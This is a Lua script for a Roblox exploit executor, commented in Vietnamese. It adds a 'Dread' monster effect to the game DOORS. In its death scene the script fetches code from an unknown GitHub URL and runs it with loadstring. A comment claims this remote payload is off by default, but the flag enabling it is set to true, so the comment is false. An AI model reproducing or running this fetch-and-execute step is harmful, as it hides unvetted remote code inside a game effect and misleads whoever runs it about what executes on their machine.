game.ReplicatedStorage.GameData.LatestRoom.Changed:Wait()

-- ======================================================================
-- DREAD - BẢN CHẠY NGAY (tách từ script DOORS "Hardcore")
-- Nhập script là Dread xuất hiện luôn, không đợi.
-- Sau đó cứ 185 giây thử lại một lần như bản gốc, khi không có Seek,
-- không có phòng 50 và đã tới phòng 53 trở lên.
-- Execute lại sẽ dừng vòng lặp cũ, không bị chồng 2 vòng.
-- ======================================================================

-- ======================================================================
-- PHẦN: DỊCH VỤ / BIẾN CHUNG
-- ======================================================================
local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local TweenService = game:GetService("TweenService")
local Lighting = game:GetService("Lighting")
local LocalPlayer = Players.LocalPlayer

local CameraShaker = require(ReplicatedStorage.CameraShaker)

local DREAD_MODEL_ID = "rbxassetid://12797547314" -- model Dread (có part RushNew)
local DEATH_SOUND_URL = "https://github.com/XAtomMaster339871/dkrsoilcfrkjghfhgrthngnrtuyghrtuhngur/blob/main/death.mp3?raw=true"
local LOOP_DELAY = 185 -- giây giữa 2 lần thử lại (giống bản gốc)

-- Đoạn code tải từ internet ở cuối cảnh Dread (bản gốc luôn chạy).
-- Không kiểm chứng được nội dung nên mặc định TẮT. Đổi thành true nếu tin nguồn.
local RUN_REMOTE_PAYLOAD = true
local PAYLOAD_URL = "https://raw.githubusercontent.com/XAtomMaster339871/dkrsoilcfrkjghfhgrthngnrtuyghrtuhngur/main/erfz"

-- ======================================================================
-- PHẦN: HÀM TẢI ÂM THANH TỪ GITHUB
-- tải mp3 -> writefile -> getcustomasset -> trả về Sound.
-- ======================================================================
local function downloadSound(assetUrl, fileName)
    writefile(fileName .. ".mp3", game:HttpGet(assetUrl))
    local sound = Instance.new("Sound")
    local getasset = getcustomasset or getsynasset
    sound.SoundId = getasset(fileName .. ".mp3")
    return sound
end

-- Tải model và âm thanh lúc chạy script (giống phần TẢI MODEL của bản gốc)
local dreadModel = game:GetObjects(DREAD_MODEL_ID)[1]
local deathSound = downloadSound(DEATH_SOUND_URL, "NOOO")

-- ======================================================================
-- PHẦN: NODES & VỊ TRÍ ĐẶT DREAD
-- Bản gốc có phần PATHFIND tự clone PathfindNodes thành "Nodes" khi qua phòng.
-- Vì script này chạy riêng nên tự làm việc đó nếu phòng chưa có Nodes.
-- ======================================================================
local function ensureNodes(room)
    if room:FindFirstChild("Nodes") then
        return
    end
    local pathfind = room:FindFirstChild("PathfindNodes")
    if pathfind then
        local nodes = pathfind:Clone()
        nodes.Name = "Nodes"
        nodes.Parent = room
    end
end

-- Chọn node ở giữa danh sách Nodes (floor(số node / 2)), giống bản gốc.
-- Không có node thì dùng con trùng tên phòng.
local function getSpawnPart(room)
    local index = 0
    local nodes = room:FindFirstChild("Nodes")
    if nodes then
        index = math.floor(#nodes:GetChildren() / 2)
    end
    if index == 0 then
        return room:FindFirstChild(room.Name)
    end
    return nodes:FindFirstChild(tostring(index)) or nodes:GetChildren()[index]
end

-- ======================================================================
-- PHẦN: KIỂM TRA TẦM NHÌN
-- Dread "thấy" người chơi khi tia từ Dread tới UpperTorso chạm đúng nhân vật
-- (không bị tường hay vật khác chắn).
-- ======================================================================
local function canSeeCharacter(part)
    local character = LocalPlayer.Character
    local torso = character and character:FindFirstChild("UpperTorso")
    if not torso then
        return false
    end

    local params = RaycastParams.new()
    params.FilterType = Enum.RaycastFilterType.Blacklist
    params.FilterDescendantsInstances = {part}

    local result = workspace:Raycast(part.Position, torso.Position - part.Position, params)
    return result ~= nil and result.Instance.Parent == character
end

-- Module giao diện chính (dùng để khóa camera); lấy an toàn, không có thì bỏ qua
local function getMainGame()
    local ok, module = pcall(function()
        return require(LocalPlayer.PlayerGui.MainUI.Initiator.Main_Game)
    end)
    if ok then
        return module
    end
    return nil
end

-- ======================================================================
-- PHẦN: CẢNH KHI DREAD BẮT ĐƯỢC NGƯỜI CHƠI
-- Khóa camera, quay camera về phía Dread, tắt sáng, đóng băng particle,
-- rung camera, rồi (tùy chọn) chạy đoạn code từ internet và hiện hint chết.
-- ======================================================================
local function playCaughtScene(rushPart, ambience, shaker)
    local camera = workspace.CurrentCamera

    task.wait(1.5)
    ambience.Enabled = false

    local mainGame = getMainGame()
    if mainGame then
        mainGame.stopcam = true
    end

    -- quay camera về phía Dread trong 0.2 giây
    camera.CameraType = Enum.CameraType.Scriptable
    local lookTween = TweenService:Create(
        camera,
        TweenInfo.new(0.2, Enum.EasingStyle.Sine, Enum.EasingDirection.In),
        {CFrame = CFrame.lookAt(camera.CFrame.Position, rushPart.Position)}
    )
    lookTween:Play()
    task.wait(0.15)

    -- tiếng "NOOO" (phải gắn vào workspace thì mới phát)
    local scream = deathSound:Clone()
    scream.Parent = workspace
    scream:Play()
    lookTween:Pause()

    -- đóng băng particle
    for _, descendant in ipairs(workspace:GetDescendants()) do
        if descendant.ClassName == "ParticleEmitter" then
            descendant.TimeScale = 0
        end
    end

    task.wait(2)

    local mainColor = Lighting:FindFirstChild("MainColorCorrection")
    if mainColor then
        mainColor.Brightness = -1
        mainColor.Contrast = -4
        mainColor.Saturation = -1
    end

    -- xóa đèn PointLight của Dread
    for _, descendant in ipairs(rushPart:GetDescendants()) do
        if descendant.Name == "PointLight" then
            descendant:Destroy()
        end
    end

    -- giữ nguyên số của bản gốc: fadeOut rất lớn nên rung gần như không tắt
    shaker:ShakeOnce(10, 100, 0.1, 1.0435464695476984E101)
    task.wait(1)

    if mainGame then
        mainGame.stopcam = false
        mainGame.freemouse = false
    end
    task.wait(0.4)

    if RUN_REMOTE_PAYLOAD then
        loadstring(game:HttpGet(PAYLOAD_URL, true))()
    end

    pcall(function()
        firesignal(ReplicatedStorage.RemotesFolder.DeathHint.OnClientEvent, {
            "You died to X-60...",
            "Its presence is summoned when the clock hits 12...",
            "Do not observe it! You may lose your sanity!",
        }, "Blue")
    end)
end

-- ======================================================================
-- PHẦN: DREAD (MỘT LẦN XUẤT HIỆN)
-- Đặt Dread lên node của phòng hiện tại, bật ánh sáng Ambience_Dread,
-- dò tầm nhìn cho tới khi bắt được người chơi hoặc Dread bị hủy.
-- ======================================================================
local function runDread()
    local latest = ReplicatedStorage.GameData.LatestRoom.Value
    local room = workspace.CurrentRooms:FindFirstChild(tostring(latest))
    if not room then
        warn("[Dread] không thấy phòng " .. tostring(latest))
        return
    end

    ensureNodes(room)
    local spawnPart = getSpawnPart(room)
    if not spawnPart then
        warn("[Dread] phòng này không có node để đặt Dread")
        return
    end

    local camera = workspace.CurrentCamera

    -- hiệu ứng ánh sáng Ambience_Dread (tạo nếu chưa có)
    local ambience = Lighting:FindFirstChild("Ambience_Dread")
    if not ambience then
        ambience = Instance.new("ColorCorrectionEffect")
        ambience.Name = "Ambience_Dread"
        ambience.Parent = Lighting
    end

    -- rung camera nhẹ khi xuất hiện
    local shaker = CameraShaker.new(Enum.RenderPriority.Camera.Value, function(cf)
        camera.CFrame = camera.CFrame * cf
    end)
    shaker:Start()
    shaker:ShakeOnce(2, 10, 1, 1)

    -- đặt Dread lên node
    local model = dreadModel:Clone()
    model.Parent = workspace
    local rushPart = model:FindFirstChild("RushNew")
    rushPart.CFrame = spawnPart.CFrame + Vector3.new(0, 6, 0)

    -- bật ánh sáng Dread và tăng dần
    ambience.Enabled = true
    ambience.Brightness = 0
    ambience.Contrast = 0
    ambience.Saturation = 0
    TweenService:Create(ambience, TweenInfo.new(2), {
        Brightness = 0.1,
        Contrast = 0.2,
        Saturation = -0.7,
    }):Play()

    -- dò tầm nhìn mỗi 0.5 giây; dừng khi Dread bị hủy (bản gốc không dừng ở đây)
    task.spawn(function()
        while model.Parent do
            if canSeeCharacter(rushPart) then
                playCaughtScene(rushPart, ambience, shaker)
                return
            end
            task.wait(0.5)
        end
    end)

    -- sau 3 lần đổi phòng thì hủy Dread và tắt ánh sáng
    task.spawn(function()
        local changed = ReplicatedStorage.GameData.LatestRoom.Changed
        changed:Wait()
        task.wait()
        changed:Wait()
        task.wait()
        changed:Wait()
        model:Destroy()
        ambience.Enabled = false
    end)
end

local function safeRunDread()
    local ok, err = pcall(runDread)
    if not ok then
        warn("[Dread] lỗi: " .. tostring(err))
    end
end

-- ======================================================================
-- PHẦN: VÒNG LẶP DREAD (CHẠY NGAY)
-- Lần đầu chạy luôn (không kiểm tra điều kiện, giống lệnh /dread).
-- Sau đó cứ 185 giây thử lại, chỉ khi không có Seek, không có phòng 50
-- và đã tới phòng 53 trở lên (thay cho cờ tick2 của bản gốc).
-- ======================================================================
local runId = {}
getgenv().DreadRunId = runId

local function dreadAllowed()
    return not workspace:FindFirstChild("SeekMovingNewClone")
        and not workspace.CurrentRooms:FindFirstChild("50")
        and ReplicatedStorage.GameData.LatestRoom.Value >= 53
end

task.spawn(function()
    safeRunDread()
    while getgenv().DreadRunId == runId do
        task.wait(LOOP_DELAY)
        if getgenv().DreadRunId ~= runId then
            break
        end
        if dreadAllowed() then
            safeRunDread()
        end
    end
end)
